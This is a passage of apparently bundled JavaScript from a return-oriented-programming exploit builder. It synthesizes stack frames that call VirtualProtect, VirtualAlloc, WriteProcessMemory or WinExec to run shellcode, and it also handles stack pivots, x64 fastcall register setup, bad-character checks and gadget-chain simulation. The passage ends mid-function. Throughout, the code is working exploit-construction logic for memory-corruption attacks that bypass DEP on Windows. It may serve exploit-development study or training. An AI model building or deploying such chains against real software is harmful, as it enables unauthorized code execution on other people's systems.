          { role: "api-address", placeholder: "GETPROCADDRESS", comment: "GetProcAddress" },
          { role: "return-address", placeholder: "RETURN_ADDR", comment: "return address (e.g. resolved function or next stage)" },
          { role: "arg1-hModule", placeholder: "HMODULE", comment: "hModule (from LoadLibraryA return value)" },
          { role: "arg2-lpProcName", placeholder: "LP_PROCNAME", comment: "lpProcName (pointer to function name string)" }
        ];
      case "Stack Pivot":
        return [
          { role: "pivot-target", placeholder: "PIVOT_TARGET", comment: "pivot target address" }
        ];
    }
  }
  function checkAddressBadchars(addr, badchars, label) {
    const hits = badcharHits2(Number(addr & BigInt(4294967295)), badchars);
    if (hits.length > 0) {
      return { kind: "violation", source: label, message: `${label} ${hex322(addr)} contains badchar byte(s) ${byteList2(hits)}.` };
    }
    return void 0;
  }
  function buildFrameSlots(frameDefs, badchars, startOffset) {
    const placeholders = /* @__PURE__ */ new Set();
    const violations = [];
    const warnings = [];
    const slots = [];
    let offset = startOffset;
    for (const def of frameDefs) {
      let step;
      if (def.value !== void 0) {
        const v = def.value >>> 0;
        const hits = badcharHits2(v, badchars);
        if (hits.length > 0) {
          violations.push({
            kind: "violation",
            source: def.role,
            message: `${def.comment}: ${hex322(v)} contains badchar byte(s) ${byteList2(hits)}.`
          });
        }
        step = { kind: "value", value: v, comment: def.comment };
      } else {
        placeholders.add(def.placeholder);
        warnings.push({
          kind: "warning",
          source: def.role,
          message: `${def.placeholder}: placeholder value must be checked against badchars after resolution.`
        });
        step = { kind: "value", placeholder: def.placeholder, comment: def.comment };
      }
      slots.push({ offset, size: 4, role: def.role, step });
      offset += 4;
    }
    return { slots, placeholders: [...placeholders], violations, warnings };
  }
  function checkPayloadLength(totalBytes, state) {
    const max = state.constraints.maximumPayloadLength;
    if (max !== void 0 && totalBytes > max) {
      return {
        kind: "blocker",
        source: "payload-length",
        message: `Layout requires ${totalBytes} bytes but maximumPayloadLength is ${max}.`
      };
    }
    return void 0;
  }
  function synthesizeDirectApi(plan, state, badchars) {
    const frameDefs = apiFrameSlots(plan.strategy);
    const apiSlot = frameDefs.shift();
    const { slots, placeholders, violations, warnings } = buildFrameSlots(frameDefs, badchars, 0);
    const apiStep = { kind: "value", placeholder: apiSlot.placeholder, comment: `saved EIP = ${apiSlot.comment} (direct overwrite)` };
    const allPlaceholders = /* @__PURE__ */ new Set([apiSlot.placeholder, ...placeholders]);
    warnings.push({
      kind: "warning",
      source: "api-address",
      message: `${apiSlot.placeholder}: saved EIP must contain the API address; check against badchars after resolution.`
    });
    const allSlots = [
      { offset: -4, size: 4, role: "saved-eip", step: apiStep },
      ...slots
    ];
    const totalBytes = allSlots.length * 4;
    const lengthCheck = checkPayloadLength(totalBytes, state);
    if (lengthCheck) {
      return blocked(plan, "DIRECT_API", [lengthCheck]);
    }
    const hasViolations = violations.length > 0;
    return {
      status: hasViolations ? "complete-with-violations" : "complete",
      layoutProduced: true,
      constraintCompatible: !hasViolations,
      planId: plan.id,
      strategy: plan.strategy,
      shape: "SYNTHETIC_STDCALL_FRAME",
      entryPath: "DIRECT_API",
      slots: allSlots,
      totalBytes,
      placeholders: [...allPlaceholders],
      blockers: [],
      violations,
      warnings
    };
  }
  function synthesizeRetToFrame(index, plan, state, badchars) {
    const retGadget = findRetGadget(index);
    const retAddr = firstKnownAddress(retGadget);
    const violations = [];
    const warnings = [];
    const retCheck = checkAddressBadchars(retAddr, badchars, "ret gadget");
    if (retCheck) violations.push(retCheck);
    const retStep = {
      kind: "gadget",
      address: retAddr,
      comment: `saved EIP = ret gadget (dispatches to frame at ESP)`
    };
    const frameDefs = apiFrameSlots(plan.strategy);
    const { slots: frameSlots, placeholders, violations: frameViolations, warnings: frameWarnings } = buildFrameSlots(frameDefs, badchars, 0);
    violations.push(...frameViolations);
    warnings.push(...frameWarnings);
    const allSlots = [
      { offset: -4, size: 4, role: "saved-eip", step: retStep },
      ...frameSlots
    ];
    const totalBytes = allSlots.length * 4;
    const lengthCheck = checkPayloadLength(totalBytes, state);
    if (lengthCheck) {
      return blocked(plan, "RET_TO_FRAME", [lengthCheck]);
    }
    const hasViolations = violations.length > 0;
    return {
      status: hasViolations ? "complete-with-violations" : "complete",
      layoutProduced: true,
      constraintCompatible: !hasViolations,
      planId: plan.id,
      strategy: plan.strategy,
      shape: "SYNTHETIC_STDCALL_FRAME",
      entryPath: "RET_TO_FRAME",
      slots: allSlots,
      totalBytes,
      placeholders,
      blockers: [],
      violations,
      warnings
    };
  }
  function synthesizePivotToFrame(index, plan, state, badchars, pivotSel) {
    const violations = [];
    const warnings = [];
    const pivotCheck = checkAddressBadchars(pivotSel.semantics.address, badchars, "pivot gadget");
    if (pivotCheck) violations.push(pivotCheck);
    const pivotStep = {
      kind: "gadget",
      address: pivotSel.semantics.address,
      comment: `saved EIP = pivot: ${pivotSel.semantics.sequence}`
    };
    const pivotDestStep = {
      kind: "value",
      placeholder: "PIVOT_DEST",
      comment: "pivot destination (controlled region holding the stdcall frame)"
    };
    const frameDefs = apiFrameSlots(plan.strategy);
    const { slots: frameSlots, placeholders: framePlaceholders, violations: frameViolations, warnings: frameWarnings } = buildFrameSlots(frameDefs, badchars, 8);
    violations.push(...frameViolations);
    warnings.push(...frameWarnings);
    const allPlaceholders = /* @__PURE__ */ new Set(["PIVOT_DEST", ...framePlaceholders]);
    warnings.push({
      kind: "warning",
      source: "pivot-destination",
      message: "PIVOT_DEST: set to a controlled, writable region that holds the stdcall frame."
    });
    const allSlots = [
      { offset: -4, size: 4, role: "saved-eip", step: pivotStep },
      { offset: 0, size: 4, role: "pivot-destination", step: pivotDestStep },
      ...frameSlots
    ];
    const totalBytes = allSlots.length * 4;
    const lengthCheck = checkPayloadLength(totalBytes, state);
    if (lengthCheck) {
      return blocked(plan, "PIVOT_TO_FRAME", [lengthCheck]);
    }
    const hasViolations = violations.length > 0;
    return {
      status: hasViolations ? "complete-with-violations" : "complete",
      layoutProduced: true,
      constraintCompatible: !hasViolations,
      planId: plan.id,
      strategy: plan.strategy,
      shape: "STACK_PIVOT_FRAME",
      entryPath: "PIVOT_TO_FRAME",
      pivot: pivotSel.semantics,
      slots: allSlots,
      totalBytes,
      placeholders: [...allPlaceholders],
      blockers: [],
      violations,
      warnings
    };
  }
  function blocked(plan, entryPath, blockers, shape = "SYNTHETIC_STDCALL_FRAME") {
    return {
      status: "blocked",
      layoutProduced: false,
      constraintCompatible: false,
      planId: plan.id,
      strategy: plan.strategy,
      shape,
      entryPath,
      slots: [],
      totalBytes: 0,
      placeholders: [],
      blockers,
      violations: [],
      warnings: []
    };
  }
  var FASTCALL_ARG_REGISTERS = ["rcx", "rdx", "r8", "r9"];
  var SHADOW_SPACE_BYTES = 32;
  function apiFastcallArgs(strategy) {
    const defs = apiFrameSlots(strategy);
    const api = defs.find((d) => d.role === "api-address");
    const args = defs.filter((d) => d.role !== "api-address" && d.role !== "return-address");
    return { api, args };
  }
  function selectRegisterLoader(index, register2) {
    const candidate = index.loadRegister(register2).filter((g) => firstKnownAddress(g) !== void 0).sort((a, b) => b.score - a.score)[0];
    if (!candidate) return void 0;
    return { gadget: candidate, address: firstKnownAddress(candidate) };
  }
  function validateForFastcallFrame(state, plan) {
    const blockers = [];
    const warnings = [];
    if (!state.control.instructionPointerControlled) {
      blockers.push({ kind: "blocker", source: "control", message: "RIP is not controlled." });
    }
    if (state.control.mechanism !== "saved-ret") {
      blockers.push({ kind: "blocker", source: "control", message: `Control mechanism "${state.control.mechanism}" is not saved-ret; FASTCALL_FRAME requires ret-based control transfer.` });
    }
    if (!state.stack.writable) {
      blockers.push({ kind: "blocker", source: "stack", message: "Stack region after RSP is not writable." });
    }
    if (plan.apiResolution === "iat" && state.constraints.apiResolution === "direct") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires IAT resolution but exploit state constrains to direct resolution." });
    }
    if (plan.apiResolution === "direct" && state.constraints.apiResolution === "iat") {
      blockers.push({ kind: "blocker", source: "resolution", message: "Plan requires direct resolution but exploit state constrains to IAT resolution." });
    }
    return {
      viable: blockers.length === 0,
      entryPath: blockers.length === 0 ? "FASTCALL_FRAME" : void 0,
      blockers,
      warnings
    };
  }
  function synthesizeFastcallFrame(index, plan, state, badchars) {
    const { api, args } = apiFastcallArgs(plan.strategy);
    const violations = [];
    const warnings = [];
    const blockers = [];
    const placeholders = /* @__PURE__ */ new Set();
    const slots = [];
    let offset = 0;
    const pushSlot = (role, step) => {
      slots.push({ offset, size: 8, role, step });
      offset += 8;
    };
    const regArgs = args.slice(0, 4);
    const stackArgs = args.slice(4);
    regArgs.forEach((arg, i) => {
      const reg = FASTCALL_ARG_REGISTERS[i];
      const loader = selectRegisterLoader(index, reg);
      if (loader) {
        const addrHits = badcharHitsWidth(loader.address, badchars, 8);
        if (addrHits.length > 0) {
          violations.push({ kind: "violation", source: `setup-${reg}`, message: `${reg} loader ${hexWidth(loader.address, 8)} ('${gadgetSequence(loader.gadget)}') contains badchar byte(s) ${byteList2(addrHits)}.` });
        }
        pushSlot(`setup-pop-${reg}`, { kind: "gadget", address: loader.address, comment: `${reg} = ${arg.comment}  (via '${gadgetSequence(loader.gadget)}')` });
      } else {
        blockers.push({ kind: "blocker", source: `setup-${reg}`, message: `No corpus gadget loads ${reg} (need e.g. 'pop ${reg} ; ret') for ${arg.comment}.` });
        const ph = `POP_${reg.toUpperCase()}_RET`;
        placeholders.add(ph);
        pushSlot(`setup-pop-${reg}`, { kind: "gadget", placeholder: ph, comment: `${reg} loader (supply 'pop ${reg} ; ret')` });
      }
      if (arg.value !== void 0) {
        const hits = badcharHitsWidth(arg.value, badchars, 8);
        if (hits.length > 0) {
          violations.push({ kind: "violation", source: arg.role, message: `${arg.comment}: ${hexWidth(arg.value, 8)} contains badchar byte(s) ${byteList2(hits)} (x64 value is 8 bytes; construct it if nulls are forbidden).` });
        }
        pushSlot(`${arg.role}-in-${reg}`, { kind: "value", value: arg.value >>> 0, comment: `${reg} = ${arg.comment}` });
      } else {
        placeholders.add(arg.placeholder);
        warnings.push({ kind: "warning", source: arg.role, message: `${arg.placeholder}: placeholder for ${reg}; check against badchars across all 8 bytes after resolution.` });
        pushSlot(`${arg.role}-in-${reg}`, { kind: "value", placeholder: arg.placeholder, comment: `${reg} = ${arg.comment}` });
      }
    });
    placeholders.add(api.placeholder);
    warnings.push({ kind: "warning", source: "api-address", message: `${api.placeholder}: API address reached by ret (call target); check against badchars after resolution.` });
    pushSlot("api-address", { kind: "value", placeholder: api.placeholder, comment: `${api.comment} (reached by ret)` });
    placeholders.add("RETURN_ADDR");
    warnings.push({ kind: "warning", source: "return-address", message: "RETURN_ADDR: where the API returns (e.g. jmp/ret to shellcode); check against badchars after resolution." });
    pushSlot("return-address", { kind: "value", placeholder: "RETURN_ADDR", comment: "return address consumed by the API's ret (post-call control)" });
    for (let i = 0; i < SHADOW_SPACE_BYTES / 8; i++) {
      pushSlot("shadow-space", { kind: "value", value: 0, comment: `shadow space ${i + 1}/4 (home space for the callee)` });
    }
    stackArgs.forEach((arg, i) => {
      if (arg.value !== void 0) {
        const hits = badcharHitsWidth(arg.value, badchars, 8);
        if (hits.length > 0) {
          violations.push({ kind: "violation", source: arg.role, message: `${arg.comment}: ${hexWidth(arg.value, 8)} contains badchar byte(s) ${byteList2(hits)}.` });
        }
        pushSlot(arg.role, { kind: "value", value: arg.value >>> 0, comment: `stack arg ${i + 5}: ${arg.comment}` });
      } else {
        placeholders.add(arg.placeholder);
        warnings.push({ kind: "warning", source: arg.role, message: `${arg.placeholder}: stack argument ${i + 5}; check against badchars after resolution.` });
        pushSlot(arg.role, { kind: "value", placeholder: arg.placeholder, comment: `stack arg ${i + 5}: ${arg.comment}` });
      }
    });
    const totalBytes = slots.length * 8;
    const alignment = state.stack.alignment;
    if (alignment !== void 0 && alignment % 16 !== 0) {
      warnings.push({ kind: "warning", source: "alignment", message: `Stack alignment is ${alignment}-byte; the x64 fastcall ABI needs 16-byte alignment at the call. Insert an alignment gadget (e.g. 'add rsp, 8 ; ret' or a bare 'ret') if the call lands misaligned.` });
    } else {
      warnings.push({ kind: "warning", source: "alignment", message: "Chain assumes RSP is 16-byte aligned when the API is entered; verify and insert an alignment 'ret' / 'add rsp, 8 ; ret' if not." });
    }
    const controlledAfter = state.stack.controlledAfterEsp;
    if (controlledAfter < totalBytes) {
      blockers.push({ kind: "blocker", source: "stack", message: `Only ${controlledAfter} bytes controlled after RSP; ${totalBytes} needed for the ${plan.strategy} fastcall frame (register-setup gadgets + API + return + shadow space).` });
    }
    const lengthCheck = checkPayloadLength(totalBytes, state);
    if (lengthCheck) blockers.push(lengthCheck);
    if (blockers.length > 0) {
      return blocked(plan, "FASTCALL_FRAME", blockers, "FASTCALL_REGISTER_FRAME");
    }
    const hasViolations = violations.length > 0;
    return {
      status: hasViolations ? "complete-with-violations" : "complete",
      layoutProduced: true,
      constraintCompatible: !hasViolations,
      planId: plan.id,
      strategy: plan.strategy,
      shape: "FASTCALL_REGISTER_FRAME",
      entryPath: "FASTCALL_FRAME",
      slots,
      totalBytes,
      placeholders: [...placeholders],
      blockers: [],
      violations,
      warnings
    };
  }
  function synthesize(index, plan, state) {
    var _a;
    const badchars = uniqueBytes3(state.constraints.badchars);
    if (((_a = state.pointerSize) != null ? _a : 4) === 8) {
      const fastcallVal = validateForFastcallFrame(state, plan);
      if (fastcallVal.viable) {
        const result3 = synthesizeFastcallFrame(index, plan, state, badchars);
        result3.warnings.push(...fastcallVal.warnings);
        return result3;
      }
      return blocked(plan, "FASTCALL_FRAME", fastcallVal.blockers.map((b) => __spreadProps(__spreadValues({}, b), { source: `FASTCALL_FRAME/${b.source}` })), "FASTCALL_REGISTER_FRAME");
    }
    const retToFrameVal = validateForRetToFrame(state, plan, index);
    const directApiVal = validateForDirectApi(state, plan);
    const pivotVal = validateForPivotToFrame(state, plan, index);
    if (retToFrameVal.viable) {
      const result3 = synthesizeRetToFrame(index, plan, state, badchars);
      result3.warnings.push(...retToFrameVal.warnings);
      return result3;
    }
    if (directApiVal.viable) {
      const result3 = synthesizeDirectApi(plan, state, badchars);
      result3.warnings.push(...directApiVal.warnings);
      return result3;
    }
    if (pivotVal.viable) {
      const pivotSel = selectPivotGadget(index, state);
      const result3 = synthesizePivotToFrame(index, plan, state, badchars, pivotSel);
      result3.warnings.push(...pivotVal.warnings);
      return result3;
    }
    return {
      status: "blocked",
      layoutProduced: false,
      constraintCompatible: false,
      planId: plan.id,
      strategy: plan.strategy,
      shape: "SYNTHETIC_STDCALL_FRAME",
      entryPath: "DIRECT_API",
      slots: [],
      totalBytes: 0,
      placeholders: [],
      blockers: [
        ...retToFrameVal.blockers.map((b) => __spreadProps(__spreadValues({}, b), { source: `RET_TO_FRAME/${b.source}` })),
        ...directApiVal.blockers.map((b) => __spreadProps(__spreadValues({}, b), { source: `DIRECT_API/${b.source}` })),
        ...pivotVal.blockers.map((b) => __spreadProps(__spreadValues({}, b), { source: `PIVOT_TO_FRAME/${b.source}` }))
      ],
      violations: [],
      warnings: []
    };
  }
  function synthesisRows(result3) {
    var _a;
    if (!result3.layoutProduced) {
      return [
        {
          Plan: result3.planId.toString(),
          Strategy: `${result3.strategy} / ${result3.shape}`,
          Status: result3.status,
          Path: result3.entryPath,
          Diagnostic: result3.blockers.map((b) => b.message).join(" ")
        }
      ];
    }
    const rows = [];
    rows.push({
      Plan: result3.planId.toString(),
      Strategy: `${result3.strategy} / ${result3.shape}`,
      Status: result3.status,
      Path: result3.entryPath,
      Layout: result3.layoutProduced ? "produced" : "none",
      Compatible: result3.constraintCompatible ? "yes" : "no"
    });
    for (const slot of result3.slots) {
      const ps = slot.size === 8 ? 8 : 4;
      rows.push({
        Offset: slot.offset < 0 ? `${slot.offset}` : `+${slot.offset}`,
        Role: slot.role,
        Word: slot.step.kind === "gadget" ? hexWidth(slot.step.address, ps) : (_a = slot.step.placeholder) != null ? _a : hexWidth(slot.step.value, ps),
        Comment: slot.step.comment
      });
    }
    for (const v of result3.violations) {
      rows.push({ Diagnostic: "VIOLATION", Detail: v.message });
    }
    return rows;
  }

  // src/rop/exploit_frame.ts
  function buildExploitFrame(strategy, retAddrWord, writableWord) {
    const junk = { value: 2425393296, comment: "junk" };
    switch (strategy) {
      case "VirtualProtect":
        return [
          retAddrWord,
          { placeholder: "SHELLCODE", comment: "lpAddress (shellcode start on stack)" },
          { value: 513, comment: "dwSize" },
          { value: 64, comment: "flNewProtect = PAGE_EXECUTE_READWRITE" },
          writableWord
        ];
      case "VirtualAlloc":
        return [
          retAddrWord,
          { placeholder: "SHELLCODE", comment: "lpAddress (NULL = OS chooses, or BUF+N)" },
          { value: 4096, comment: "dwSize = 0x1000" },
          { value: 4096, comment: "flAllocationType = MEM_COMMIT" },
          { value: 64, comment: "flProtect = PAGE_EXECUTE_READWRITE" }
        ];
      case "WriteProcessMemory":
        return [
          retAddrWord,
          { value: 4294967295, comment: "hProcess = GetCurrentProcess()" },
          { placeholder: "DEST", comment: "lpBaseAddress (executable destination)" },
          { placeholder: "SHELLCODE", comment: "lpBuffer (shellcode on stack)" },
          { placeholder: "SHELLCODE_LEN", comment: "nSize (shellcode byte count)" },
          writableWord
        ];
      case "VirtualProtectEx":
        return [
          retAddrWord,
          { value: 4294967295, comment: "hProcess = GetCurrentProcess()" },
          { placeholder: "SHELLCODE", comment: "lpAddress" },
          { value: 513, comment: "dwSize" },
          { value: 64, comment: "flNewProtect = PAGE_EXECUTE_READWRITE" },
          writableWord
        ];
      case "VirtualAllocEx":
        return [
          retAddrWord,
          { value: 4294967295, comment: "hProcess = GetCurrentProcess()" },
          { placeholder: "SHELLCODE", comment: "lpAddress" },
          { value: 4096, comment: "dwSize" },
          { value: 4096, comment: "flAllocationType = MEM_COMMIT" },
          { value: 64, comment: "flProtect = PAGE_EXECUTE_READWRITE" }
        ];
      case "WinExec":
        return [
          retAddrWord,
          { placeholder: "CMD_STRING", comment: "lpCmdLine pointer" },
          { value: 1, comment: "uCmdShow = SW_SHOWNORMAL" }
        ];
      default:
        return [retAddrWord, junk];
    }
  }

  // src/rop/chain_verifier.ts
  function hexW(v, ps) {
    return hexWord(v, ps);
  }
  function wordBytes(value, ps) {
    const byteMask = BigInt(255);
    const out = [];
    for (let i = 0; i < ps; i++) out.push(Number(value >> BigInt(i * 8) & byteMask));
    return out;
  }
  function resolveStepWord(step) {
    if (step.kind === "gadget" && step.address !== void 0) return step.address;
    if (step.valueBig !== void 0) return step.valueBig;
    if (step.value !== void 0) return BigInt(step.value >>> 0);
    return void 0;
  }
  function stepWordHex(step, ps) {
    const v = resolveStepWord(step);
    return v !== void 0 ? hexW(v, ps) : ps === 8 ? "????????????????" : "????????";
  }
  function analyzeStatic(input) {
    var _a, _b, _c;
    const { steps, badchars } = input;
    const ps = (_a = input.pointerSize) != null ? _a : 4;
    const badSet = new Set(badchars.map((b) => b & 255));
    const hits = [];
    const unresolved = [];
    const assumptions = [];
    for (let i = 0; i < steps.length; i++) {
      const step = steps[i];
      const byteOffset = i * ps;
      if (step.placeholder) {
        unresolved.push({
          stepIndex: i,
          byteOffset,
          placeholder: step.placeholder,
          comment: step.comment
        });
        continue;
      }
      const word = resolveStepWord(step);
      if (word === void 0) continue;
      if (badSet.size > 0) {
        const bytes = wordBytes(word, ps);
        for (let pos = 0; pos < ps; pos++) {
          if (badSet.has(bytes[pos])) {
            hits.push({
              stepIndex: i,
              byteOffset: byteOffset + pos,
              byte: bytes[pos],
              bytePosition: pos,
              dwordHex: hexW(word, ps),
              comment: step.comment
            });
          }
        }
      }
    }
    const totalBytes = steps.length * ps;
    const aligned = totalBytes % ps === 0;
    let frameCheck;
    if (input.api || input.expectedArgCount !== void 0) {
      const apiName = (_b = input.api) != null ? _b : "";
      const knownArgCount = (_c = input.expectedArgCount) != null ? _c : STDCALL_ARG_COUNT[apiName];
      if (knownArgCount === void 0) {
        frameCheck = {
          api: apiName,
          expectedArgCount: 0,
          expectedFrameWords: 0,
          status: "unknown_api",
          detail: `Unknown API "${apiName}" \u2014 cannot validate frame structure. Known APIs: ${Object.keys(STDCALL_ARG_COUNT).join(", ")}`
        };
      } else {
        const expectedWords = 1 + knownArgCount;
        const hasGadgets = steps.some((s) => s.kind === "gadget");
        if (hasGadgets) {
          frameCheck = {
            api: apiName,
            expectedArgCount: knownArgCount,
            expectedFrameWords: expectedWords,
            status: "not_checked",
            detail: `${apiName} expects ${expectedWords} frame words (1 retaddr + ${knownArgCount} args); chain contains gadget machinery \u2014 frame word count not verifiable from flat steps, verify against builder output`
          };
        } else {
          const actualCount = steps.length;
          let status;
          let detail;
          if (actualCount < expectedWords) {
            status = "too_few";
            detail = `${apiName} requires ${expectedWords} frame words (1 retaddr + ${knownArgCount} args), but chain has ${actualCount}`;
          } else if (actualCount > expectedWords) {
            status = "too_many";
            detail = `${apiName} requires ${expectedWords} frame words (1 retaddr + ${knownArgCount} args), but chain has ${actualCount}`;
          } else {
            status = "ok";
            detail = `Frame matches ${apiName}: ${expectedWords} words (1 retaddr + ${knownArgCount} args)`;
          }
          frameCheck = { api: apiName, expectedArgCount: knownArgCount, expectedFrameWords: expectedWords, status, detail };
        }
      }
    }
    if (badchars.length === 0) {
      assumptions.push("No bad characters specified \u2014 byte-level check skipped");
    } else {
      assumptions.push(`Bad characters: ${badchars.map((b) => `0x${(b & 255).toString(16).padStart(2, "0")}`).join(" ")}`);
    }
    if (unresolved.length > 0) {
      assumptions.push(`${unresolved.length} placeholder(s) must be resolved before deployment`);
    }
    const gadgetSteps = steps.filter((s) => s.kind === "gadget");
    if (gadgetSteps.length > 0) {
      assumptions.push(`${gadgetSteps.length} gadget address(es) assumed stable (non-ASLR module, preferred base)`);
    }
    const frameOk = !frameCheck || frameCheck.status === "ok" || frameCheck.status === "not_checked";
    return {
      valid: hits.length === 0 && unresolved.length === 0 && aligned && frameOk,
      dwordCount: steps.length,
      totalStackBytes: totalBytes,
      alignment: aligned ? "aligned" : "misaligned",
      badcharHits: hits,
      unresolvedPlaceholders: unresolved,
      frameCheck,
      assumptions
    };
  }
  function lookupGadgetByAddress(corpus, address) {
    for (const g of corpus.gadgets) {
      for (const loc of g.locations) {
        if (loc.virtualAddress !== void 0 && BigInt(loc.virtualAddress) === address) {
          return g;
        }
      }
    }
    return void 0;
  }
  function semanticModelGap(gadget) {
    const semantic = gadget.semanticSummary;
    if (!(semantic == null ? void 0 : semantic.summary) || !semantic.instructionSemantics) return void 0;
    const reasons = [];
    if (semantic.summary.flowEffects.values.unknown) reasons.push("unknown control-flow target");
    if (semantic.summary.stackDelta.values.unknown) reasons.push("unknown stack delta");
    if (semantic.instructionSemantics.some((entry) => !entry.supported)) reasons.push("unsupported instruction");
    if (reasons.length === 0) return void 0;
    return `semantic engine cannot fully model this gadget (${reasons.join(", ")}); hand-trace register effects below may be optimistic \u2014 confirm in WinDbg`;
  }
  function cloneRegs(regs) {
    return __spreadValues({}, regs);
  }
  var X86_REGS = ["eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp"];
  var X64_REGS = ["rax", "rbx", "rcx", "rdx", "rsi", "rdi", "rbp", "rsp", "r8", "r9", "r10", "r11", "r12", "r13", "r14", "r15"];
  function regsFor(ps) {
    return ps === 8 ? X64_REGS : X86_REGS;
  }
  function derefRegex(ps) {
    return ps === 8 ? /\[(r[a-z0-9]{1,3})\]/ : /\[(e[a-z]{2})\]/;
  }
  function regWriteRegex(ps) {
    return ps === 8 ? /^(r[a-z0-9]{1,3}) ←/ : /^(e[a-z]{2}) ←/;
  }
  function simulateGadget(gadget, regs, steps, currentIndex, ps) {
    var _a, _b, _c, _d, _e, _f, _g, _h, _i;
    const sideEffects = [];
    const popTargets = [];
    const REGS2 = regsFor(ps);
    const mask = ps === 8 ? (BigInt(1) << BigInt(64)) - BigInt(1) : BigInt(4294967295);
    const isConcrete = (s) => !!s && /^0x[0-9a-f]+$/i.test(s);
    let consumed = 0;
    for (const instr of gadget.instructions) {
      const m = instr.mnemonic.toLowerCase();
      const ops = instr.operands.map((o) => o.trim().toLowerCase());
      if (m === "ret") {
        break;
      }
      if (m === "pop") {
        const reg = ops[0];
        if (reg && REGS2.includes(reg)) {
          consumed++;
          const targetIdx = currentIndex + consumed;
          if (targetIdx < steps.length) {
            const targetStep = steps[targetIdx];
            const val = resolveStepWord(targetStep);
            regs[reg] = val !== void 0 ? hexW(val, ps) : (_a = targetStep.placeholder) != null ? _a : "?";
            popTargets.push({ reg, stepIndex: targetIdx });
          } else {
            regs[reg] = "? (past end of chain)";
            sideEffects.push(`pop ${reg} reads past chain end`);
          }
        }
      } else if (m === "xchg") {
        const [a, b] = ops;
        if (a && b && REGS2.includes(a) && REGS2.includes(b)) {
          const tmp = (_b = regs[a]) != null ? _b : "?";
          regs[a] = (_c = regs[b]) != null ? _c : "?";
          regs[b] = tmp;
          sideEffects.push(`xchg ${a}, ${b}`);
        }
      } else if (m === "mov") {
        const dst = ops[0];
        const src = ops[1];
        if (dst && src) {
          if (REGS2.includes(dst) && REGS2.includes(src)) {
            regs[dst] = (_d = regs[src]) != null ? _d : "?";
            sideEffects.push(`${dst} \u2190 ${src} (${(_e = regs[src]) != null ? _e : "?"})`);
          } else if (REGS2.includes(dst)) {
            const match = derefRegex(ps).exec(src);
            if (match) {
              const ptrReg = match[1];
              regs[dst] = `*[${(_f = regs[ptrReg]) != null ? _f : ptrReg}]`;
              sideEffects.push(`${dst} \u2190 *[${ptrReg}] (runtime deref)`);
            } else {
              regs[dst] = "?";
            }
          } else {
            const dstMatch = derefRegex(ps).exec(dst);
            if (dstMatch && REGS2.includes(src)) {
              sideEffects.push(`*[${dstMatch[1]}] \u2190 ${src} (${(_g = regs[src]) != null ? _g : "?"})`);
            }
          }
        }
      } else if (m === "add" || m === "sub") {
        const reg = ops[0];
        if (reg && REGS2.includes(reg)) {
          const immMatch = /^(?:0x)?([0-9a-f]+)$/i.exec((_h = ops[1]) != null ? _h : "");
          if (immMatch && isConcrete(regs[reg])) {
            const current = BigInt(regs[reg]) & mask;
            const imm = BigInt(`0x${immMatch[1]}`) & mask;
            const result3 = (m === "add" ? current + imm : current - imm) & mask;
            regs[reg] = hexW(result3, ps);
          } else {
            regs[reg] = "?";
          }
          sideEffects.push(`${m} ${reg}, ${ops[1]}`);
        }
      } else if (m === "xor") {
        const [a, b] = ops;
        if (a === b && REGS2.includes(a)) {
          regs[a] = hexW(BigInt(0), ps);
          sideEffects.push(`${a} \u2190 0 (xor self)`);
        } else if (a && REGS2.includes(a)) {
          regs[a] = "?";
          sideEffects.push(`xor ${a}, ${b} (clobber)`);
        }
      } else if (m === "neg" || m === "not" || m === "inc" || m === "dec") {
        const reg = ops[0];
        if (reg && REGS2.includes(reg)) {
          if (isConcrete(regs[reg])) {
            const v = BigInt(regs[reg]) & mask;
            let result3;
            if (m === "neg") result3 = -v & mask;
            else if (m === "not") result3 = v ^ mask;
            else if (m === "inc") result3 = v + BigInt(1) & mask;
            else result3 = v - BigInt(1) & mask;
            regs[reg] = hexW(result3, ps);
          } else {
            regs[reg] = "?";
          }
          sideEffects.push(`${m} ${reg}`);
        }
      } else if (m === "jmp") {
        sideEffects.push(`jmp ${ops[0]} (dispatch)`);
        break;
      } else if (m === "push") {
        if (ops[0] && REGS2.includes(ops[0])) {
          sideEffects.push(`push ${ops[0]} (${(_i = regs[ops[0]]) != null ? _i : "?"})`);
        }
      } else if (m === "nop" || m === "int3") {
      } else {
        if (ops[0] && REGS2.includes(ops[0])) {
          sideEffects.push(`${instr.originalText} (may clobber ${ops[0]})`);
        }
      }
    }
    return { consumed, sideEffects, popTargets };
  }
  function analyzeRuntime(input) {
    var _a, _b, _c;
    const { steps, corpus } = input;
    const ps = (_a = input.pointerSize) != null ? _a : 4;
    if (!corpus) {
      return {
        available: false,
        reason: "No ROP corpus loaded \u2014 runtime trace requires gadget instruction data. Load a corpus with rop.scan() first.",
        trace: [],
        finalRegisters: {},
        registerClobbers: [],
        assumptions: [],
        semanticGaps: []
      };
    }
    const regs = {};
    for (const r of regsFor(ps)) regs[r] = "?";
    const trace = [];
    const assumptions = [];
    const semanticGaps = [];
    const registerWrites = /* @__PURE__ */ new Map();
    let i = 0;
    while (i < steps.length) {
      const step = steps[i];
      const espOffset = i * ps;
      const dword = stepWordHex(step, ps);
      if (step.placeholder) {
        trace.push({
          stepIndex: i,
          espOffset,
          dwordHex: "????????",
          action: `PLACEHOLDER: ${step.placeholder}`,
          kind: "placeholder",
          registersAfter: cloneRegs(regs),
          sideEffects: [],
          notes: [`Unresolved: ${step.placeholder} \u2014 ${step.comment}`]
        });
        i++;
        continue;
      }
      if (step.kind === "gadget" && step.address !== void 0) {
        const gadget = lookupGadgetByAddress(corpus, step.address);
        const instrText = gadget ? gadget.instructions.map((ins) => ins.normalizedText || ins.originalText).join(" ; ") : "? (not in corpus)";
        if (!gadget) {
          trace.push({
            stepIndex: i,
            espOffset,
            dwordHex: dword,
            action: `GADGET: ${dword} \u2014 ${step.comment}`,
            kind: "gadget",
            registersAfter: cloneRegs(regs),
            sideEffects: [],
            notes: [`Address ${dword} not found in corpus \u2014 cannot trace instructions`]
          });
          assumptions.push(`Gadget at ${dword} not in corpus; register effects unknown from step ${i} onward`);
          i++;
          continue;
        }
        const { consumed, sideEffects, popTargets } = simulateGadget(gadget, regs, steps, i, ps);
        const gap = semanticModelGap(gadget);
        if (gap) {
          const scoped = `step ${i} (${dword}): ${gap}`;
          semanticGaps.push(scoped);
        }
        for (const { reg, stepIndex } of popTargets) {
          const writes2 = (_b = registerWrites.get(reg)) != null ? _b : [];
          writes2.push(stepIndex);
          registerWrites.set(reg, writes2);
        }
        for (const effect of sideEffects) {
          const match = regWriteRegex(ps).exec(effect);
          if (match) {
